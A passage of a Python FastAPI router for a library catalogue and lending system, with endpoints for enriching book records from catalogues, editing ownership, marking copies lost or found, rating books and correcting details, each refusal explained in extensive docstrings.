            # `POST /authors/identifiers`. `evidence.apply_record` writes no
            # assertions, so the search branch has nothing to write even by
            # mistake, which is the property ADR 0006 gets from it for
            # Classifications.
            #
            # Held rather than recorded here: the write happens below
            # `evidence.apply_record` in `enrich_book`, once the Book's credit
            # line is final.
            return result.record, None, result.record.author_identifiers

    # **Before the title search and after the ISBN, which is the whole
    # ordering.** A store's own identifier is an exact key, so it outranks
    # matching by title and author; an ISBN is an exact key the free
    # catalogues answer to, so it outranks a metered one.
    #
    # A Google Play Books Takeout is the case this exists for: it carries a
    # volume id on every book and no ISBN anywhere, so without this branch
    # every book of an imported library is matched by its title.
    volume_id = _resolvable_volume_id(book)
    if volume_id is not None:
        volume = await volume_of(volume_id)
        if volume.found:
            assert volume.record is not None  # noqa: S101  narrowing, not validation
            # No assertions, unlike the ISBN branch above. `Record.
            # author_identifiers` is empty for every source but the DNB, so
            # there is nothing here to record even by mistake, and
            # `evidence.apply_own_volume` writes no Classification. The volume
            # id travels with the record because it picks the door in
            # `enrich_book`, which compares it with the record's own id, so a
            # value answered by mistake on another branch writes no id.
            return volume.record, volume_id, ()
    return None, None, ()


@router.post("/{book_id}/enrich/apply", response_model=BookEnrichmentOut)
def apply_enrichment(
    payload: BookMatch,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
    overwrite: Annotated[bool, Query(description="Replace fields that already have a value")] = False,
) -> BookEnrichmentOut:
    """Fill this book in from an edition the member picked.

    Separate from `POST /enrich`, which chooses for them. This exists because
    choosing automatically is wrong often enough to matter: a paperback and its
    hardback are different page counts and different covers, and a search will
    happily return the wrong printing of the right book. Nothing is written
    until somebody has looked at the candidates and said which one it is.

    The merge rule is the same either way, and it is the server's rather than
    the client's: only empty fields are filled unless `overwrite` is set, so a
    publisher somebody typed in by hand is never quietly replaced.

    Selecting the row also confirms its categories, series, Google Books
    volume id and Classifications. Automatic enrichment and refresh do not have
    that confirmation, so they write none of them, but for the volume id a
    lookup by the book's own id found and that carries it.
    """
    _refuse_unknown_schemes(payload.classifications, db)
    # The body goes in whole. `evidence.confirm` reads the twelve names it
    # writes off the `BookMatch`, so `source` and `suggested_tag_ids` are
    # excluded by it never naming them, and a field added to the schema cannot
    # be written here by forgetting to list it. The Classifications go in as
    # the model validated them, and this is the only route they cross on.
    updated = evidence.confirm(
        book,
        payload,
        db,
        evidence.Policy.OVERWRITE if overwrite else evidence.Policy.FILL_GAPS,
    )
    _refuse_a_description_beyond_its_adder(db, book, updated)
    if updated:
        _store_cover(book)
        db.commit()
        db.refresh(book)

    return BookEnrichmentOut(book=book_to_out(book, current_user, db), updated_fields=updated, found=True)


@router.get("/{book_id}/enrich/candidates", response_model=list[BookMatch])
async def enrichment_candidates(
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> list[BookMatch]:
    """Other editions of this book, so the right one can be chosen.

    Useful when the automatic match picks a different printing: the page count
    and cover of a paperback and its hardback are not the same.

    **Two routes, and `metadata.candidates` holds the rule between them.** Open
    Library's work cluster answers this exactly, when it has the book; the
    search across every catalogue answers it approximately, for everything
    else, and is ranked so a German edition of a German book is not buried
    under whatever Google happened to return first.
    """
    query = " ".join(part for part in (book.title, book.author) if part)

    # `candidates` refuses on the search roster rather than the lookup one,
    # because it runs a title search internally: it reaches the catalogues by the
    # query above and not by this book's ISBN. Both the roster and the wording are
    # the door's.
    matches = await catalogue_access.Enquiry.for_a_member_request(
        db, member=current_user.username
    ).candidates(query, isbn=book.isbn, limit=5, prefer_language=book.language)
    return _match_rows(matches, all_tags=None)


#: The `code` on the 409 refusing a copy that is out: withdrawing it, trashing
#: it or merging it away. `COPY_ON_LOAN` in the frontend's `lib/refusals.ts`.
COPY_ON_LOAN: Final = "copy_on_loan"


def _refuse_a_copy_on_loan(db: Session, books: list[Book], message: str) -> None:
    """409 with `COPY_ON_LOAN` when any of `books` has an open loan.

    The caller resolved and authorised every Book, the scope `Loans.open_on`
    is for.
    """
    if Loans.open_on(db, [book.id for book in books]):
        raise _a_copy_on_loan(message)


def _a_copy_on_loan(message: str) -> HTTPException:
    """The 409 with `COPY_ON_LOAN`, for a caller that found the copy out itself."""
    return HTTPException(
        status_code=status.HTTP_409_CONFLICT,
        detail={"message": message, "code": COPY_ON_LOAN},
    )


#: The `code` on the 409 refusing to put a record set's Book on an instance
#: with another: adding a copy of it, or merging it (owner, Q330, ticket 896).
RECORD_SET_BOOK: Final = "record_set_book"


def _a_set_book(message: str) -> HTTPException:
    """The 409 with `RECORD_SET_BOOK`."""
    return HTTPException(
        status_code=status.HTTP_409_CONFLICT,
        detail={"message": message, "code": RECORD_SET_BOOK},
    )


def _refuse_a_copy_of_a_set_book(book: Book) -> None:
    """409 with `RECORD_SET_BOOK` where `book` is a record set's: a vendor
    update rewrites its description, which a copy would share (Q327)."""
    if book.record_set_id is not None:
        raise _a_set_book(
            "A vendor's licensed ebook takes no copy. Add the library's own copy as a book of its own."
        )


@contextmanager
def _a_set_book_answers_409(
    message: str = "A vendor's licensed ebook is never merged with another book.",
) -> Iterator[None]:
    """Answer `folding.ASetBook` with the `RECORD_SET_BOOK` 409, worded for a merge unless told.

    Nothing to roll back: `fold` and `relink` raise it before their first write.
    """
    try:
        yield
    except folding.ASetBook as refused:
        raise _a_set_book(message) from refused


@router.patch("/{book_id}/ownership", response_model=BookOut)
def set_ownership(
    payload: OwnershipUpdate,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Say whether this copy is on the shelf.

    **Withdrawing a copy that is out is a 409** carrying `code: copy_on_loan`:
    the desk reads only owned copies, so a withdrawn copy on loan could no
    longer be scanned back in. Return it first.

    **Setting or clearing `lost` is a 409** carrying `code: lost_by_verb`,
    save withdrawing a lost copy: `_refuse_lost_by_verb` says why. An edit
    racing a declare, a mark or a find is the 409 `_edit_ownership` answers.

    **Setting or clearing `licensed` is a 409** carrying `code:
    licensed_by_load`: `_refuse_licensed_by_load` says why.
    """
    _refuse_lost_by_verb(book, payload.ownership)
    _refuse_licensed_by_load(book, payload.ownership)
    if payload.ownership == OwnershipStatus.WITHDRAWN:
        _refuse_a_copy_on_loan(db, [book], "A copy on loan is returned before it is withdrawn.")
    now = datetime.now(UTC).replace(tzinfo=None)
    before, withdrawn_at = book.ownership, book.withdrawn_at
    _edit_ownership(db, book, payload.ownership, payload.withdrawal_reason, now)
    tallies.count_holding(db, book, before, now, withdrawn_at=withdrawn_at)
    db.commit()
    db.refresh(book)
    return book_to_out(book, current_user, db)


#: The `code` on the 409 an ownership edit or the bulk ownership verb answers
#: when it would set or clear `lost` (ticket 844).
LOST_BY_VERB: Final = "lost_by_verb"
#: The `code` on the 409 an ownership edit or the bulk ownership verb answers
#: when it would set or clear `licensed` (ticket 896).
LICENSED_BY_LOAD: Final = "licensed_by_load"
#: The `code` on the 409 marking a copy lost answers when it is not on the shelf.
NOT_ON_THE_SHELF: Final = "not_on_the_shelf"
#: The `code` on the 409 finding a copy answers when it is not lost.
NOT_LOST: Final = "not_lost"
#: The `code` on the 409 an ownership edit answers when the copy moved since it was read.
OWNERSHIP_MOVED: Final = "ownership_moved"


def _edit_ownership(
    db: Session, book: Book, to: OwnershipStatus, reason: WithdrawalReason | None, at: datetime
) -> None:
    """Write an ownership edit by `lending.edit_ownership`, or 409 `ownership_moved`.

    **Conditional on what `_refuse_lost_by_verb` read**, so a declare, a mark
    or a find committing between the read and the write is not overwritten,
    which would set or clear lost past its verbs (ticket 844).
    """
    had_a_number = book.accession is not None
    try:
        lending.edit_ownership(db, book, to, reason, at)
    except lending.OwnershipMoved as moved:
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={"message": "This copy changed while it was being edited.", "code": OWNERSHIP_MOVED},
        ) from moved
    # `Book.change_ownership` numbers a copy that came to be held; it says
    # nothing back, so the number appearing is what tells.
    if not had_a_number and book.accession is not None:
        printing.queue_labels(db, [book.id], at)


def _refuse_lost_by_verb(book: Book, wanted: OwnershipStatus) -> None:
    """409 `lost_by_verb` when an ownership edit would make this copy lost, or
    make a lost copy anything but withdrawn.

    **Lost moves only through declare, mark and found** (ticket 844), the
    verbs that will move the money: an edit that set or cleared it could charge
    nobody for a lost copy or strand the refund a found one is due. Withdrawing
    a lost copy is allowed, since the library has decided it is gone for good,
    and nothing is refunded for it.
    """
    if wanted == OwnershipStatus.LOST or (
        book.ownership == OwnershipStatus.LOST and wanted != OwnershipStatus.WITHDRAWN
    ):
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={
                "message": "A copy is marked lost or found by its own action, not by an ownership edit.",
                "code": LOST_BY_VERB,
            },
        )


def _refuse_licensed_by_load(book: Book, wanted: OwnershipStatus) -> None:
    """409 `licensed_by_load` when an ownership edit would make this copy
    licensed or make a licensed Book anything else.

    **A Book is licensed exactly when it belongs to a record set** (owner Q325,
    `models.LICENSED_IS_A_SETS_SQL`), so only a set's load sets it and only
    withdrawing the set takes it away. Refused here rather than left to the
    constraint, which would answer 500.
    """
    if OwnershipStatus.LICENSED in (wanted, book.ownership):
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={
                "message": "A licensed ebook belongs to its record set; its ownership is not edited.",
                "code": LICENSED_BY_LOAD,
            },
        )


def _refuse_unless_on_the_shelf(book: Book) -> None:
    """Raise `lending.OwnershipMoved` unless this copy was read owned: only a copy on the shelf is lost."""
    if book.ownership != OwnershipStatus.OWNED:
        raise lending.OwnershipMoved(f"book {book.id} is {book.ownership}, not on the shelf")


@router.post("/{book_id}/lost", response_model=BookOut)
def mark_lost(book: BookToLose, db: DbSession, current_user: CurrentUser) -> BookOut:
    """Mark a copy on the shelf lost: one a stocktake could not find, with no loan to declare.

    **Only an owned copy with no open loan**: a copy that is out is lost by
    declaring its loan lost, which closes the loan with it, so this answers
    409 `copy_on_loan`; any other ownership answers 409 `not_on_the_shelf`.
    Charges nobody, since no patron had it. A copy that moved since it was
    read, a second mark among them, answers the same `not_on_the_shelf`.
    """
    if Loans.open_on(db, [book.id]):
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={"message": "A copy on loan is lost by declaring its loan lost.", "code": COPY_ON_LOAN},
        )
    try:
        _refuse_unless_on_the_shelf(book)
        lending.lose(db, book, datetime.now(UTC).replace(tzinfo=None))
    except lending.OwnershipMoved as moved:
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={"message": "Only a copy on the shelf can be marked lost.", "code": NOT_ON_THE_SHELF},
        ) from moved
    db.commit()
    db.refresh(book)
    return book_to_out(book, current_user, db)


@router.post("/{book_id}/found", response_model=BookOut)
def mark_found(book: BookToLose, db: DbSession, current_user: CurrentUser) -> BookOut:
    """Put a lost copy back on the shelf, as owned. 409 `not_lost` for any other copy.

    A lost loan on it stays lost: the loan closed when it was declared, and
    finding the copy does not reopen it. A desk return scan finds a copy the
    same way. Conditional on lost in the write (`lending.find`), so of two
    finds of one copy, here or at the desk, the second answers `not_lost`.
    Its replacement is settled as found, and what was paid on it shows as a
    refund due in the patron's Fees box (`fees.found`).
    A found copy a patron waits for is put aside for them, as at the desk
    (`lending.capture`, ticket 843).
    """
    now = datetime.now(UTC).replace(tzinfo=None)
    try:
        lending.find(db, book, now)
    except lending.OwnershipMoved as moved:
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={"message": "Only a lost copy can be found.", "code": NOT_LOST},
        ) from moved
    fees.found(db, book, current_user, now)
    lending.capture(db, book, now, library_today=circulation.library_today(db, now))
    db.commit()
    db.refresh(book)
    return book_to_out(book, current_user, db)


@router.patch("/{book_id}/rating", response_model=BookOut)
def set_rating(
    payload: BookRatingUpdate,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Rate a book, or clear the rating with a null.

    Read access, like status, and for the same reason: a rating is one person's
    opinion and changes nothing for anyone else. It deliberately does not touch
    the reading dates, because rating a book is not a claim about having
    finished it just now.
    """
    Reading.by(db, current_user.id).rate(book.id, payload.rating)
    db.commit()
    return book_to_out(book, current_user, db)


@router.patch("/{book_id}/discuss", response_model=BookOut)
def set_discuss(
    payload: BookDiscussUpdate,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Offer to talk about this book, or withdraw the offer.

    Read access, like status and rating: it is the caller's own flag on a book
    they can see, and it changes nothing about the book itself.

    Unlike those two it is **read by everybody**, which is the point. It says
    nothing about whether the caller has read the book; `my_status` stays
    private.

    Creates the `user_books` row when there is none, exactly as the status and
    rating paths do: absence of a row means unread, not the absence of a
    member.
    """
    Reading.by(db, current_user.id).offer_to_discuss(book.id, payload.wants_to_discuss)
    db.commit()
    return book_to_out(book, current_user, db)


#: What a private item's edit is refused for when it would reach somebody else:
#: the instance's text, its shelf cover, and every table hanging off the
#: instance beside its items (headings, pending headings, identifiers, links),
#: which a door names in `changed` by its table name. Derived from the schema,
#: so a table moved onto `instances` is refused at every door that reports it
#: without an edit here. The cover is an image rather than text, but an upload
#: from a private item would show that member's image to every sibling's
#: audience all the same. Not the provenance pair: it only follows a change of
#: this text (`evidence.touched`, a refresh's origin), so an item's own ISBN
#: edit, which flips the flag, is not refused.
_SHARED_TEXT: Final = (
    frozenset(book_columns.INSTANCE_TEXT)
    | frozenset(book_columns.WORK_COVER)
    | frozenset(
        table.name for table in children_of_instances(Base.metadata) if table.name != Book.__tablename__
    )
)

#: The `code` of that refusal, for a client to word it in the reader's
#: language; `DESCRIPTION_SHARED` in the frontend's `BookDetail/hooks.ts`.
DESCRIPTION_SHARED: Final = "description_shared"


def _refuse_a_description_beyond_its_adder(db: Session, book: Book, changed: Iterable[str]) -> None:
    """A 409, with nothing written, where `changed` reaches a sibling the editor may not write for.

    **The owner's rule (2026-11-23)**: an edit of the shared description from a
    private item goes through only when every item of its instance is private
    and was added by the same member (`shelf.describes_beyond_its_adder`). Each
    door that writes the description from a member's request calls this after
    its write and before its commit, so the rollback discards the whole request,
    headings and all. Asked after the write because only the write knows what
    changed: a refresh that matches the stored record changes nothing and is not
    refused. The two cover doors ask before their write instead, because a
    file written over the instance's name is not put back by the rollback.
    `changed` names columns, and the table a door wrote rows of where
    the rows hang off the instance (`_SHARED_TEXT`). **One call site for the
    question**: `test_shelf` counts it.
    """
    if _SHARED_TEXT.isdisjoint(changed) or not describes_beyond_its_adder(db, book):
        return
    db.rollback()
    raise HTTPException(
        status_code=status.HTTP_409_CONFLICT,
        detail={
            "message": (
                "This private copy shares its description with a copy somebody else can see."
                " Edit the description from a public copy, where there is one,"
                " or edit only this copy's own fields."
            ),
            "code": DESCRIPTION_SHARED,
        },
    )


#: The `code` of the 409 refusing an existing number another copy carries, so
#: the client words it; `EXISTING_NUMBER_TAKEN` in the frontend's `BookDetail/hooks.ts`.
EXISTING_NUMBER_TAKEN: Final = "existing_number_taken"


def _refuse_a_taken_existing_number(db: Session, changed: Iterable[str]) -> None:
    """A 409, with nothing written, where the existing number just set is another copy's.

    **Asked of the unique index by a flush rather than by a query**, because a
    query for the number would read every Book past the Shelf, and the index
    holds over trashed and private copies too: two copies of one library never
    share a number, whoever can see them (ticket 830). The answer says only
    that the number is taken, never which copy carries it. Flushed only when
    the number changed, so the other fields of the request, which the body
    validated, are the one other thing this flush writes.
    """
    if "existing_number" not in changed:
        return
    try:
        db.flush()
    except IntegrityError as taken:
        db.rollback()
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={
                "message": "Another copy already carries this existing number.",
                "code": EXISTING_NUMBER_TAKEN,
            },
        ) from taken


def _count_a_new_condition(db: Session, book: Book, before: dict[str, Any], changed: list[str]) -> None:
    """Count the copy damaged where this edit marked it so (`tallies.count_condition`)."""
    if "condition" in changed:
        tallies.count_condition(db, book, before["condition"], datetime.now(UTC).replace(tzinfo=None))


@router.patch("/{book_id}", response_model=BookOut)
def update_book_details(
    payload: BookDetailsUpdate,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Correct the catalogue entry by hand.

    `exclude_unset` is what makes a partial update partial: an absent field is
    left alone and an explicit null clears where the column allows one. Without
    it every unsent field would arrive as None and wipe the record, which is the
    classic PATCH bug. A null for a column the database will not leave empty is
    refused by `BookDetailsUpdate` before it reaches here, because it used to
    reach the flush and answer 500.

    **`categories` clears on an empty list rather than on a null**, because its
    request shape is a list and its column is one joined string. This is the
    only route that removes a subject: the create route writes them, the
    catalogue gap fill and the merge's absorb add them, and an overwriting
    enrich cannot empty the column because the merge skips an empty incoming
    value. Before this the only removal was deleting the book, and the column
    is served to readers with no account.

    **A 409, with nothing written, where a private copy's edit of the shared
    description would reach a copy somebody else can see**: the description
    belongs to every copy of the book (`docs/data-model.md`).

    **A 409 likewise where the existing number set is another copy's**
    (`_refuse_a_taken_existing_number`), asked before anything else can flush.
    """
    fields = payload.model_dump(exclude_unset=True)
    # The loop rather than one `pop` per name, for the reason `_create_book`
    # gives at its own pop: this list and the import time refusal beneath
    # `BookDetailsUpdate` are the same object, so a container field added to
    # that body stops every test run there rather than reaching this `setattr`
    # and failing the flush on somebody's library.
    reshaped = [name for name in POPPED_BEFORE_THE_ASSIGNMENT if name in fields]
    for name in reshaped:
        fields.pop(name)

    # Compared as stored, after the row's own `@validates` hooks, so a blank
    # sent for a null is no change. Saving an untouched form must not mark the
    # record as corrected here.
    before = {field: getattr(book, field) for field in fields}
    for field, value in fields.items():
        setattr(book, field, value)
    changed = [field for field in fields if getattr(book, field) != before[field]]
    _refuse_a_taken_existing_number(db, changed)

    # Paired with the pop deliberately, exactly as at the create door: a pop
    # with no write is a 200 that accepted a field and stored nothing, which is
    # the quietest failure available here.
    # `tests/schemas/test_book.py::TestEveryReshapedFieldIsWrittenAtTheRoute`
    # reads this function's source and holds both halves.
    if "categories" in reshaped:
        joined = join_categories(payload.categories)
        if book.categories != joined:
            changed.append("categories")
        book.categories = joined

    _refuse_a_description_beyond_its_adder(db, book, changed)
    evidence.touched(book, changed)
    _count_a_new_condition(db, book, before, changed)
    db.commit()
    db.refresh(book)
    return book_to_out(book, current_user, db)
